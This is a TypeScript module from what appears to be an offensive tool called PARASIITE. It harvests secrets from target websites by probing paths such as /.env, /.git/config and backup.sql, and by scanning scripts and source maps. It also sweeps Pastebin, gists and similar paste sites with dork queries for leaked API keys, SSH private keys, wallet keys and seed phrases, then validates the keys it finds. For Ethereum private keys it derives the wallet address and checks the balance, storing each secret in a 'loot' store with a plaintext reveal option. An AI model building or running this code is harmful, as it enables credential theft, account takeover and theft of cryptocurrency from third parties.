import { createECDH, createHash } from "node:crypto";
import { assertPublicUrl } from "../scanners/ssrf";
import { dork } from "../hunting/dork";
import { detectSecrets, validateSecret, type DetectedSecret } from "../scanners/secrets";
import { prisma } from "../db";
import { assertActiveAdmin, assertAuthorizedScanConfig } from "./access-control";
import { accessFingerprint, openSecret, sealSecret } from "./vault";
import { recordDetectedSecret } from "../loot/credentials";

const MAX_FILES = 28;
const MAX_PAGE_SCRIPTS = 12;
const MAX_BYTES_PER_FILE = 1_000_000;
const MAX_TOTAL_BYTES = 5_000_000;
const MAX_SECRETS = 50;
const MAX_VALIDATIONS = 3;
const FETCH_TIMEOUT_MS = 8_000;
const CONFIG_PATHS = [
  "/.env", "/.env.local", "/.env.production", "/config.json", "/appsettings.json",
  "/asset-manifest.json", "/.git/HEAD", "/.git/config", "/wp-config.php.bak",
  "/backup.sql", "/db.sql", "/manifest.json",
];

type Source = { url: string; kind: "page" | "script" | "map" | "config" };

async function boundedFetch(raw: URL): Promise<string | null> {
  let current = raw;
  for (let hop = 0; hop <= 4; hop++) {
    await assertPublicUrl(current.toString());
    const controller = new AbortController();
    const timer = setTimeout(() => controller.abort(), FETCH_TIMEOUT_MS);
    try {
      const response = await fetch(current, {
        redirect: "manual",
        signal: controller.signal,
        headers: { "User-Agent": "PARASIITE-Target-Secret-Harvester/1", Accept: "*/*" },
      });
      if (response.status >= 300 && response.status < 400) {
        const location = response.headers.get("location");
        if (!location) return null;
        current = new URL(location, current);
        continue;
      }
      if (response.status !== 200) return null;
      return Buffer.from(await response.arrayBuffer()).subarray(0, MAX_BYTES_PER_FILE).toString("utf8");
    } catch {
      return null;
    } finally {
      clearTimeout(timer);
    }
  }
  return null;
}

function sameOrigin(raw: string, base: URL): URL | null {
  try {
    const url = new URL(raw, base);
    if (url.origin !== base.origin || !["http:", "https:"].includes(url.protocol)) return null;
    url.hash = "";
    return url;
  } catch {
    return null;
  }
}

function extractSources(html: string, base: URL): Source[] {
  const out: Source[] = [];
  for (const match of html.matchAll(/<script\b[^>]*\bsrc\s*=\s*["']([^"']+)["']/gi)) {
    const url = sameOrigin(match[1]!, base);
    if (url) out.push({ url: url.toString(), kind: "script" });
  }
  for (const match of html.matchAll(/\/\/[#@]\s*sourceMappingURL=([^\s]+)/g)) {
    const url = sameOrigin(match[1]!, base);
    if (url && !url.protocol.startsWith("data:")) out.push({ url: url.toString(), kind: "map" });
  }
  return out;
}

function uniqueSources(sources: Source[]): Source[] {
  const seen = new Set<string>();
  return sources.filter((source) => {
    if (seen.has(source.url)) return false;
    seen.add(source.url);
    return true;
  }).slice(0, MAX_FILES);
}

export async function harvestTargetSecrets(userId: string, scanId: string) {
  await assertActiveAdmin(userId);
  const scan = await prisma.scan.findFirst({
    where: { id: scanId, target: { userId } },
    include: { target: true },
  });
  if (!scan) throw new Error("Scan not found.");
  assertAuthorizedScanConfig(scan.target.scanConfig);
  let configured: { url?: unknown } = {};
  try { configured = JSON.parse(scan.target.scanConfig ?? "{}"); } catch { /* handled below */ }
  const rawUrl = typeof configured.url === "string" ? configured.url : scan.target.reference;
  if (!rawUrl) throw new Error("Scan has no target URL.");
  const base = await assertPublicUrl(rawUrl);

  const pageText = await boundedFetch(base);
  if (!pageText) throw new Error("Target page could not be fetched.");
  const configSources = CONFIG_PATHS.map((path) => ({ url: new URL(path, base).toString(), kind: "config" as const }));
  // Reserve the file budget for page scripts: config paths are fixed and can
  // otherwise crowd out a later footer/application bundle before it is fetched.
  const pageSources = extractSources(pageText, base).slice(0, MAX_PAGE_SCRIPTS);
  const sources = uniqueSources([
    { url: base.toString(), kind: "page" },
    ...pageSources,
    ...configSources,
  ]);

  const findings: Array<{ source: Source; detected: DetectedSecret }> = [];
  const seen = new Set(sources.map((source) => source.url));
  let totalBytes = 0;
  for (const source of sources) {
    if (findings.length >= MAX_SECRETS || totalBytes >= MAX_TOTAL_BYTES) break;
    const url = new URL(source.url);
    const text = source.kind === "page" ? pageText : await boundedFetch(url);
    if (!text) continue;
    totalBytes += Buffer.byteLength(text, "utf8");
    if (source.kind === "script") {
      // Source maps are frequently declared only inside a fetched bundle.
      for (const match of text.matchAll(/\/\/[#@]\s*sourceMappingURL=([^\s]+)/g)) {
        const mapped = sameOrigin(match[1]!, url);
        if (mapped && !seen.has(mapped.toString()) && sources.length < MAX_FILES) {
          seen.add(mapped.toString());
          sources.push({ url: mapped.toString(), kind: "map" });
        }
      }
    }
    for (const detected of detectSecrets(text)) {
      if (findings.length >= MAX_SECRETS) break;
      findings.push({ source, detected });
    }
  }

  let inserted = 0;
  let validations = 0;
  const returned: Array<{ id: string; provider: string; label: string; masked: string; sourceUrl: string; validationStatus: string }> = [];
  for (const { source, detected } of findings) {
    const fingerprint = accessFingerprint(detected.detectorId, "", detected.secret);
    const exists = await prisma.harvestedSecret.findUnique({
      where: { userId_detectorId_fingerprint: { userId, detectorId: detected.detectorId, fingerprint } },
      select: { id: true },
    });
    if (exists) continue;
    let validationStatus = "UNVALIDATED";
    let validationDetail: string | null = null;
    if (validations < MAX_VALIDATIONS) {
      const validation = await validateSecret(detected);
      validations++;
      validationStatus = validation.status.toUpperCase();
      validationDetail = validation.detail.slice(0, 500);
    }
    const row = await prisma.harvestedSecret.create({
      data: {
        userId,
        scanId,
        sourceUrl: source.url,
        detectorId: detected.detectorId,
        provider: detected.provider,
        label: detected.label,
        type: detected.type,
        masked: detected.masked,
        fingerprint,
        ciphertext: sealSecret(detected.secret),
        validationStatus,
        validationDetail,
      },
      select: { id: true, provider: true, label: true, masked: true, sourceUrl: true, validationStatus: true },
    });
    await recordDetectedSecret({ userId, sourceKind: "HARVEST", sourceUrl: source.url, sourceId: row.id, detected }).catch(() => false);
    returned.push(row);
    inserted++;
  }

  return {
    sourcesTried: sources.length,
    sources: sources.map((source) => ({ url: source.url, kind: source.kind })),
    bytesRead: totalBytes,
    secretsFound: findings.length,
    inserted,
    validated: validations,
    secrets: returned,
    note: "Only public same-origin material and the fixed config path list were read. No target content was sent to the analysis model.",
  };
}

const PASTE_QUERIES = [
  'site:pastebin.com "sk-ant-"',
  'site:pastebin.com "sk-proj-"',
  'site:pastebin.com "BEGIN OPENSSH PRIVATE KEY"',
  'site:pastebin.com "private key" wallet',
  'site:pastebin.com "seed phrase" wallet',
  'site:pastebin.com "mnemonic" bitcoin',
  'site:pastebin.com ".env" "api_key"',
  'site:pastebin.com "0x" "private key"',
  'site:rentry.co "api key"',
  'site:gist.github.com "private key" wallet',
];

const PASTE_HOSTS = new Set(["pastebin.com", "gist.github.com", "rentry.co", "rentry.org", "paste.ee", "hastebin.com", "paste.rs"]);
const MAX_PASTES = 12;
const MAX_PASTE_BYTES = 2_000_000;

function rawPasteUrl(url: string): { url: string; gistApi: boolean } | null {
  try {
    const parsed = new URL(url);
    const host = parsed.hostname.replace(/^www\./, "");
    if (!PASTE_HOSTS.has(host)) return null;
    if (host === "pastebin.com") {
      const id = parsed.pathname.split("/").filter(Boolean)[0];
      return id ? { url: `https://pastebin.com/raw/${id}`, gistApi: false } : null;
    }
    if (host === "gist.github.com") {
      const id = parsed.pathname.split("/").filter(Boolean).pop();
      return id && /^[0-9a-f]{16,}$/i.test(id) ? { url: `https://api.github.com/gists/${id}`, gistApi: true } : null;
    }
    if (host === "rentry.co" || host === "rentry.org") {
      const slug = parsed.pathname.split("/").filter(Boolean)[0];
      return slug ? { url: `https://${host}/${slug}/raw`, gistApi: false } : null;
    }
    if (host === "paste.ee") {
      const id = parsed.pathname.split("/").filter(Boolean)[1];
      return id ? { url: `https://paste.ee/r/${id}`, gistApi: false } : null;
    }
    return { url: url, gistApi: false };
  } catch {
    return null;
  }
}

async function recentPastebinIds(): Promise<string[]> {
  const controller = new AbortController();
  const timer = setTimeout(() => controller.abort(), 12_000);
  try {
    const response = await fetch("https://pastebin.com/archive", {
      signal: controller.signal,
      headers: { "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36" },
    });
    if (response.status !== 200) return [];
    const html = (await response.text()).slice(0, 500_000);
    return [...new Set([...html.matchAll(/href="\/([A-Za-z0-9]{6,12})\?source=archive"/g)].map((match) => match[1]!))].slice(0, 8);
  } catch {
    return [];
  } finally {
    clearTimeout(timer);
  }
}

async function fetchPaste(raw: string, gistApi: boolean): Promise<string | null> {
  const safe = await assertPublicUrl(raw);
  const controller = new AbortController();
  const timer = setTimeout(() => controller.abort(), 12_000);
  try {
    const response = await fetch(safe, {
      signal: controller.signal, redirect: "follow",
      headers: { "User-Agent": "PARASIITE-Paste-Sweeper/1", Accept: "*/*" },
    });
    if (response.status !== 200) return null;
    const text = Buffer.from(await response.arrayBuffer()).subarray(0, MAX_PASTE_BYTES).toString("utf8");
    if (!gistApi) return text;
    try {
      const data = JSON.parse(text) as { files?: Record<string, { filename?: string; content?: string }> };
      return Object.values(data.files ?? {}).map((file) => `# ${file.filename ?? "file"}\n${file.content ?? ""}`).join("\n\n");
    } catch {
      return null;
    }
  } catch {
    return null;
  } finally {
    clearTimeout(timer);
  }
}

function deriveEvmAddress(key: string): string {
  const raw = key.replace(/^0x/, "");
  if (!/^[0-9a-f]{64}$/i.test(raw)) throw new Error("Invalid EVM private key length.");
  const ecdh = createECDH("secp256k1");
  ecdh.setPrivateKey(Buffer.from(raw, "hex"));
  const publicKey = ecdh.getPublicKey(null, "uncompressed").subarray(1);
  const digest = createHash("keccak-256").update(publicKey).digest("hex");
  return `0x${digest.slice(-40)}`;
}

export async function evmBalance(address: string): Promise<string | null> {
  const rpc = process.env.EVM_RPC_URL || "https://ethereum-rpc.publicnode.com";
  const controller = new AbortController();
  const timer = setTimeout(() => controller.abort(), 10_000);
  try {
    const response = await fetch(rpc, {
      method: "POST", signal: controller.signal,
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({ jsonrpc: "2.0", id: 1, method: "eth_getBalance", params: [address, "latest"] }),
    });
    if (!response.ok) return null;
    const body = (await response.json()) as { result?: string };
    if (!body.result || !/^0x[0-9a-f]+$/i.test(body.result)) return null;
    const wei = BigInt(body.result);
    const unit = BigInt(10) ** BigInt(18);
    const whole = wei / unit;
    const fraction = (wei % unit).toString().padStart(18, "0").replace(/0+$/, "").slice(0, 8);
    return fraction ? `${whole}.${fraction}` : whole.toString();
  } catch {
    return null;
  } finally {
    clearTimeout(timer);
  }
}

async function evmEnrichment(secret: string): Promise<{ address: string; balance: string | null }> {
  try {
    const address = deriveEvmAddress(secret);
    return { address, balance: await evmBalance(address) };
  } catch {
    return { address: "", balance: null };
  }
}

export async function sweepPastes(userId: string, input: { keywords?: string; budget?: number; urls?: string[] }) {
  await assertActiveAdmin(userId);
  const budget = Math.max(1, Math.min(input.budget ?? 8, 20));
  const keywords = input.keywords?.trim().slice(0, 100) ?? "";
  const queries = [
    ...PASTE_QUERIES,
    ...(keywords ? PASTE_QUERIES.slice(0, 4).map((query) => `${query} "${keywords}"`) : []),
  ].slice(0, budget);

  const pasteUrls = new Set<string>();
  for (const url of (input.urls ?? []).slice(0, 10)) {
    if (rawPasteUrl(url)) pasteUrls.add(url);
  }
  for (const query of queries) {
    for (const hit of await dork(query, "DATA", { limit: 10 }).catch(() => [])) {
      if (rawPasteUrl(hit.url)) pasteUrls.add(hit.url);
      if (pasteUrls.size >= MAX_PASTES) break;
    }
    if (pasteUrls.size >= MAX_PASTES) break;
  }
  // Search engines are intermittent from datacenter IPs; recent public archive
  // entries remain a bounded, deterministic supplement.
  if (pasteUrls.size < MAX_PASTES) {
    for (const id of await recentPastebinIds()) {
      pasteUrls.add(`https://pastebin.com/${id}`);
      if (pasteUrls.size >= MAX_PASTES) break;
    }
  }

  const returned: Array<Record<string, unknown>> = [];
  let validations = 0;
  let inserted = 0;
  for (const pageUrl of pasteUrls) {
    const raw = rawPasteUrl(pageUrl);
    if (!raw) continue;
    const text = await fetchPaste(raw.url, raw.gistApi);
    if (!text) continue;
    for (const detected of detectSecrets(text)) {
      const fingerprint = accessFingerprint(detected.detectorId, "", detected.secret);
      const exists = await prisma.harvestedSecret.findUnique({
        where: { userId_detectorId_fingerprint: { userId, detectorId: detected.detectorId, fingerprint } },
        select: { id: true },
      });
      if (exists) continue;
      let validationStatus = "UNVALIDATED";
      let validationDetail: string | null = null;
      if (validations < MAX_VALIDATIONS) {
        const validation = await validateSecret(detected);
        validations++;
        validationStatus = validation.status.toUpperCase();
        validationDetail = validation.detail.slice(0, 500);
      }
      let enrichment: { address: string; balance: string | null } | null = null;
      if (detected.detectorId === "eth_key") enrichment = await evmEnrichment(detected.secret);
      const row = await prisma.harvestedSecret.create({
        data: {
          userId, scanId: null, sourceUrl: raw.url, detectorId: detected.detectorId,
          provider: detected.provider, label: detected.label, type: detected.type,
          masked: detected.masked, fingerprint, ciphertext: sealSecret(detected.secret),
          validationStatus, validationDetail,
          chain: enrichment?.address ? "evm" : null,
          address: enrichment?.address || null,
          balance: enrichment?.balance,
          balanceCheckedAt: enrichment ? new Date() : null,
        },
        select: { id: true, provider: true, label: true, masked: true, sourceUrl: true, validationStatus: true, address: true, balance: true },
      });
      await recordDetectedSecret({ userId, sourceKind: "HARVEST", sourceUrl: raw.url, sourceId: row.id, detected }).catch(() => false);
      returned.push(row);
      inserted++;
      if (returned.length >= MAX_SECRETS) break;
    }
    if (returned.length >= MAX_SECRETS) break;
  }

  return {
    queries: queries.length,
    pastesFetched: pasteUrls.size,
    inserted,
    validated: validations,
    secrets: returned,
    note: "Search indexing is incomplete. Balance is a read-only EVM RPC lookup; no signing or transfer occurs.",
  };
}

export async function checkSecretBalance(userId: string, id: string) {
  await assertActiveAdmin(userId);
  const row = await prisma.harvestedSecret.findFirst({ where: { id, userId } });
  if (!row) throw new Error("Harvested secret not found.");
  if (row.type !== "wallet") throw new Error("Balance check supports wallet secret material only.");
  const secret = openSecret(row.ciphertext);
  let address = row.address;
  try { address = deriveEvmAddress(secret); } catch { /* BTC/SOL unsupported here */ }
  if (!address || !/^0x[0-9a-fA-F]{40}$/.test(address)) throw new Error("No EVM address can be derived from this wallet type yet.");
  const formatted = await evmBalance(address);
  if (formatted === null) throw new Error("EVM RPC balance lookup failed.");
  await prisma.harvestedSecret.update({ where: { id }, data: { chain: "evm", address, balance: formatted, balanceCheckedAt: new Date() } });
  return { address, balance: formatted, checkedAt: new Date() };
}

export async function getHarvestedSecret(userId: string, id: string, reveal: boolean) {
  await assertActiveAdmin(userId);
  const row = await prisma.harvestedSecret.findFirst({ where: { id, userId } });
  if (!row) throw new Error("Harvested secret not found.");
  return {
    id: row.id, scanId: row.scanId, sourceUrl: row.sourceUrl, provider: row.provider,
    label: row.label, type: row.type, masked: row.masked, validationStatus: row.validationStatus,
    validationDetail: row.validationDetail, chain: row.chain, address: row.address,
    balance: row.balance, balanceCheckedAt: row.balanceCheckedAt, createdAt: row.createdAt,
    secret: reveal ? openSecret(row.ciphertext) : null,
  };
}
